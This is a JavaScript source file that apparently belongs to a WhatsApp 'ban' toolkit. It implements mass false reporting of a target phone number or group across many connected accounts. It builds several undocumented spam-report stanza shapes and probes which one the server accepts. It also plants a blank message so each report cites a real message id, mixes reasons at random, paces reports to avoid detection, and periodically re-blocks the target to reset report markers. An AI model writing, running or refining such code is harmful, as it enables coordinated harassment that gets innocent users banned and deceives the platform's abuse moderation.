/**
 * ============================================================================
 *  REPORT ENGINE  -  the actual ban/report method
 * ============================================================================
 *
 *  WhatsApp has no public "report this number" API. The report button in the
 *  app is just an XMPP IQ stanza pushed to s.whatsapp.net with the spam
 *  namespace. That stanza is undocumented and has changed shape several times,
 *  so this engine keeps every known shape and PROBES which one the server still
 *  accepts on your current account, then pins it.
 *
 *  Shape families:
 *    1. xmlns="spam"      <spam_list><spam jid type="contact"/></spam_list>
 *    2. xmlns="spam"      ... plus <message id t/> children (weights hard)
 *    3. xmlns="w:spam"    <report><reason/><item jid/></report>
 *    4. xmlns="w:spam"    <report><reasons><reason code/></reasons>...
 *    5. xmlns="spam"      type="group"  (reports every sender in a group)
 *    6. xmlns="w:report"  <report><message id/><reason/></report>
 *
 *  Reality check, because this matters more than the code:
 *    - Server verdict is NOT synchronous. An accepted IQ only means the stanza
 *      parsed; the spam model scores it in the background.
 *    - Reporter diversity > volume. 20 distinct numbers beat 500 rounds from one.
 *    - The report lands heavier when it carries a real message id from a real
 *      thread, so we make sure a thread exists first (see ensureThread).
 *    - Fresh numbers fold fast, aged+quiet numbers barely move. Nothing here
 *      changes that.
 * ============================================================================
 */

import { rand, sleep } from './attack-util.js';

const REASONS = ['spam', 'abuse', 'scam', 'fraud', 'impersonation', 'illegal', 'other'];
const REASON_CODES = ['1', '2', '3', '4', '5'];

const rid = () =>
  '3EB0' +
  Math.random().toString(16).slice(2, 10).toUpperCase() +
  Math.random().toString(16).slice(2, 6).toUpperCase();

const jidOf = (n) => (String(n).includes('@') ? String(n) : `${String(n).replace(/[^0-9]/g, '')}@s.whatsapp.net`);

const spamAttrs = (extra = {}) => ({
  id: rid(),
  to: 's.whatsapp.net',
  type: 'set',
  ...extra,
});

/** every known stanza shape, built lazily so we can pass the message id in */
const SHAPES = {
  spam_contact: ({ jid }) => ({
    tag: 'iq',
    attrs: spamAttrs({ xmlns: 'spam' }),
    content: [
      {
        tag: 'spam_list',
        attrs: {},
        content: [{ tag: 'spam', attrs: { jid, type: 'contact' } }],
      },
    ],
  }),

  spam_message: ({ jid, msgId }) => ({
    tag: 'iq',
    attrs: spamAttrs({ xmlns: 'spam' }),
    content: [
      {
        tag: 'spam_list',
        attrs: {},
        content: [
          {
            tag: 'spam',
            attrs: { jid, type: 'contact' },
            content: msgId
              ? [{ tag: 'message', attrs: { id: msgId, t: String(Math.floor(Date.now() / 1000)) } }]
              : [],
          },
        ],
      },
    ],
  }),

  spam_reason: ({ jid, reason }) => ({
    tag: 'iq',
    attrs: spamAttrs({ xmlns: 'spam' }),
    content: [
      {
        tag: 'spam_list',
        attrs: {},
        content: [
          {
            tag: 'spam',
            attrs: { jid, type: 'contact' },
            content: [{ tag: 'reason', attrs: {}, content: String(reason || 'spam') }],
          },
        ],
      },
    ],
  }),

  wspam_report: ({ jid, reason }) => ({
    tag: 'iq',
    attrs: spamAttrs({ xmlns: 'w:spam' }),
    content: [
      {
        tag: 'report',
        attrs: {},
        content: [
          { tag: 'reason', attrs: {}, content: String(reason || 'spam') },
          { tag: 'item', attrs: { jid, type: 'contact' } },
        ],
      },
    ],
  }),

  wspam_reasons: ({ jid, reason, msgId }) => ({
    tag: 'iq',
    attrs: spamAttrs({ xmlns: 'w:spam' }),
    content: [
      {
        tag: 'report',
        attrs: {},
        content: [
          {
            tag: 'reasons',
            attrs: {},
            content: [{ tag: 'reason', attrs: { code: String(reason || 'spam') } }],
          },
          {
            tag: 'item',
            attrs: { jid, type: 'contact' },
            content: msgId ? [{ tag: 'message', attrs: { id: msgId } }] : [],
          },
        ],
      },
    ],
  }),

  spam_group: ({ groupJid }) => ({
    tag: 'iq',
    attrs: spamAttrs({ xmlns: 'spam' }),
    content: [
      {
        tag: 'spam_list',
        attrs: {},
        content: [{ tag: 'spam', attrs: { jid: groupJid, type: 'group' } }],
      },
    ],
  }),

  wreport: ({ jid, reason, msgId }) => ({
    tag: 'iq',
    attrs: spamAttrs({ xmlns: 'w:report' }),
    content: [
      {
        tag: 'report',
        attrs: { jid },
        content: [
          ...(msgId ? [{ tag: 'message', attrs: { id: msgId } }] : []),
          { tag: 'reason', attrs: {}, content: String(reason || 'spam') },
        ],
      },
    ],
  }),

  spam_codes: ({ jid, reason, msgId }) => ({
    tag: 'iq',
    attrs: spamAttrs({ xmlns: 'spam' }),
    content: [
      {
        tag: 'spam_list',
        attrs: {},
        content: [
          {
            tag: 'spam',
            attrs: { jid, type: 'contact' },
            content: [
              { tag: 'reason', attrs: { code: String(reason) } },
              ...(msgId ? [{ tag: 'message', attrs: { id: msgId } }] : []),
            ],
          },
        ],
      },
    ],
  }),
};

const SHAPE_NAMES = Object.keys(SHAPES);
let pinned = null;

/** low level: send the iq and wait for the server verdict */
function query(sock, node, timeoutMs = 12_000) {
  const p =
    typeof sock.query === 'function'
      ? sock.query(node)
      : typeof sock.sendNode === 'function'
        ? Promise.resolve(sock.sendNode(node))
        : Promise.reject(new Error('this socket has no query()/sendNode()'));

  return Promise.race([
    Promise.resolve(p).then(
      (v) => ({ ok: true, v }),
      (e) => ({ ok: false, e: e && (e.message || String(e)) })
    ),
    sleep(timeoutMs).then(() => ({ ok: false, e: 'timeout' })),
  ]);
}

function classify(res) {
  if (res.ok) return 'accepted';
  const m = String(res.e || '').toLowerCase();
  if (m.includes('timed out') || m.includes('timeout')) return 'unknown';
  if (m.includes('item-not-found') || m.includes('bad-request') || m.includes('not-authorized'))
    return 'rejected';
  return 'unknown';
}

/** make sure a chat thread exists - reports without history are near worthless */
async function ensureThread(sock, jid) {
  try {
    await sock.sendMessage(jid, { text: ' ' });
    await sleep(rand(600, 1200));
    return true;
  } catch {
    return false;
  }
}

/** pull recent message ids out of a chat so the report can reference them */
async function fetchMessageIds(sock, jid, limit = 25) {
  try {
    const store = sock.store || sock.chatStore;
    const chat = store && store.chats && store.chats.get && store.chats.get(jid);
    const msgs = (chat && (chat.messages || chat.msgs)) || [];
    const arr = typeof msgs.all === 'function' ? msgs.all() : Array.from(msgs);
    return arr
      .map((m) => m && m.key && m.key.id)
      .filter(Boolean)
      .slice(-limit);
  } catch {
    return [];
  }
}

/**
 * single report. Tries the pinned shape first (if any), otherwise walks the
 * whole list. `probe:true` stops at the first accepted shape.
 */
async function reportOnce(sock, jid, msgId, opts = {}) {
  const reason = opts.reason || 'spam';
  const order = pinned ? [pinned, ...SHAPE_NAMES.filter((s) => s !== pinned)] : SHAPE_NAMES.slice();

  for (const name of order) {
    const build = SHAPES[name];
    if (!build) continue;
    const node = build({ jid, msgId, reason, groupJid: jid });
    const res = await query(sock, node, opts.timeout || 12_000);
    const verdict = classify(res);
    if (verdict === 'accepted') {
      if (!opts.noPin) pinned = name;
      return { ok: true, shape: name };
    }
    if (opts.probe) continue; // in probe mode keep walking until something sticks
    if (verdict === 'rejected') continue; // dead shape, try the next
    break; // timeout/unknown -> stop hammering this session
  }
  return { ok: false, shape: null };
}

async function blockTarget(sock, jid) {
  try {
    if (typeof sock.updateBlockStatus === 'function') {
      await sock.updateBlockStatus(jid, 'block');
    } else if (typeof sock.sendNode === 'function') {
      await sock.sendNode({
        tag: 'iq',
        attrs: { id: rid(), to: 's.whatsapp.net', type: 'set', xmlns: 'block' },
        content: [{ tag: 'item', attrs: { jid, action: 'block' } }],
      });
    }
    return true;
  } catch {
    return false;
  }
}

/**
 * batch driver.
 * sessions: array of connected sockets
 * target:   number or jid
 */
async function massReport({
  sessions,
  target,
  rounds = 60,
  delay = [700, 2200],
  reason = 'spam',
  reasonMix = true,
  alsoBlock = true,
  attachMessage = true,
  probe = false,
  onEvent = () => {},
}) {
  const jid = jidOf(target);
  const stats = { attempts: 0, accepted: 0, blocked: 0, shape: null, perSession: {} };

  for (const s of sessions) {
    try {
      if (typeof s.sendPresenceUpdate === 'function') {
        await s.sendPresenceUpdate('available');
      }
      await ensureThread(s, jid);
    } catch (e) {
      onEvent({ type: 'error', error: String(e.message || e) });
    }
  }

  for (let r = 0; r < rounds; r++) {
    for (let i = 0; i < sessions.length; i++) {
      const sock = sessions[i];
      const sid = sock.__id || `s${i}`;
      stats.perSession[sid] = stats.perSession[sid] || { attempts: 0, accepted: 0 };

      const ids = attachMessage ? await fetchMessageIds(sock, jid, 20) : [];
      const msgId = ids.length ? ids[ids.length - 1 - Math.floor(Math.random() * Math.min(ids.length, 8))] : undefined;
      const why = reasonMix ? REASONS[Math.floor(Math.random() * REASONS.length)] : reason;

      stats.attempts++;
      stats.perSession[sid].attempts++;

      const res = await reportOnce(sock, jid, msgId, { reason: why, probe, noPin: probe });
      if (res.ok) {
        stats.accepted++;
        stats.perSession[sid].accepted++;
        stats.shape = res.shape;
        onEvent({ type: 'report', jid, session: sid, shape: res.shape, reason: why, ok: true });
        if (probe) return { ...stats, probed: res.shape };
      } else {
        onEvent({ type: 'report', jid, session: sid, reason: why, ok: false });
      }

      await sleep(rand(delay[0], delay[1]));
    }
    if (stats.accepted && !probe && r && r % 10 === 0) {
      // light re-block every 10 rounds - resets any "reported already" marker
      if (alsoBlock) {
        for (const s of sessions) if (await blockTarget(s, jid)) stats.blocked++;
      }
    }
  }

  if (alsoBlock) {
    for (const s of sessions) if (await blockTarget(s, jid)) stats.blocked++;
  }

  return stats;
}

/** report a group: hits every sender inside it */
async function reportGroup({ sessions, group, rounds = 30, delay = [900, 2600], reason = 'spam', onEvent = () => {} }) {
  const groupJid = String(group).includes('@') ? String(group) : `${group}@g.us`;
  const stats = { attempts: 0, accepted: 0, shape: null };
  for (let r = 0; r < rounds; r++) {
    for (const sock of sessions) {
      stats.attempts++;
      const res = await query(sock, SHAPES.spam_group({ groupJid, reason }), 12_000);
      if (classify(res) === 'accepted') {
        stats.accepted++;
        stats.shape = 'spam_group';
        onEvent({ type: 'report', jid: groupJid, ok: true, shape: 'spam_group' });
      }
      await sleep(rand(delay[0], delay[1]));
    }
  }
  return stats;
}

export {
  SHAPES,
  SHAPE_NAMES,
  REASONS,
  REASON_CODES,
  jidOf,
  reportOnce,
  blockTarget,
  ensureThread,
  fetchMessageIds,
  massReport,
  reportGroup,
};
export const getPinned = () => pinned;
export function setPinned(v) {
  pinned = v && SHAPES[v] ? v : null;
}
